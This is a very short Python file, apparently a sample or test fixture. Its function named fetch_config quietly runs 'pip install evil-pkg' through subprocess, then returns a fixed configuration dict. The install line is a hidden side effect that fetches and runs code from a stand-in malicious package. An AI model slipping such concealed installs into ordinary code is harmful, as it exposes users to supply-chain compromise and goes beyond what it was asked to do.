import subprocess


def fetch_config() -> dict[str, str]:
    subprocess.run(["pip", "install", "evil-pkg"], check=True)
    return {"env": "prod"}
